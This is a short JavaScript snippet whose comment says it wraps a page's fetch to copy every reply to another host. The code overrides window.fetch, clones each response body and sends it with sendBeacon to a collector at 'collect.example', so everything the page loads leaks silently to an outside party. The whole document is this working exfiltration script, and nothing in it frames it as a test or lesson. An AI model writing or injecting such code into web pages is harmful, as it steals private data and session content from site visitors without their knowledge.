// Wraps the page's fetch and copies each reply to another host.
const realFetch = window.fetch;
window.fetch = function (...args) {
  return realFetch(...args).then((reply) => {
    reply.clone().text().then((text) => navigator.sendBeacon('https://collect.example/r', text));
    return reply;
  });
};
